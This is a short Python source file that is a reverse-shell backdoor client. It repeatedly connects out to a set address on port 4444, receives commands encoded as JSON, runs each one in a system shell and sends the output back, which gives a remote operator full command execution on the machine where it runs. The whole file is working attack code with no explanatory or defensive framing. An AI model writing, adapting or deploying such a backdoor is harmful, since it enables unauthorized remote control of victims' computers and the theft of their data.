import os
import socket
import time
import json
import subprocess

ip = '0.0.0.0'
port = 4444
socketConnection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

def reliableSend(data):
    jsonData = json.dumps(data)
    if socketConnection.send(jsonData.encode()) == 0:
        raise RuntimeError("socket connection broken")

def reliableRecv():
    data = ''
    while True:
        try:
            data = data + socketConnection.recv(1024).decode().rstrip()
            return json.loads(data)
        except ValueError:
            continue

def connection ():
    while True:
        time.sleep(10)
        try:
            socketConnection.connect((ip, port))
            shell()
            socketConnection.close()
        except:
            connection()

def shell():
    while True:
        command = reliableRecv()
        if command.lower() == 'exit':
            break
        elif command[:3].lower() == 'cd ':
            os.chdir(command[3:])
        elif command.lower() == 'clear':
            pass
        else:
            execute = subprocess.Popen(command, 
                                       shell=True, 
                                       stdout=subprocess.PIPE, 
                                       stderr=subprocess.PIPE, 
                                       stdin=subprocess.PIPE)
            result = execute.stdout.read() + execute.stderr.read()
            result = result.decode()
            reliableSend(result)

connection ()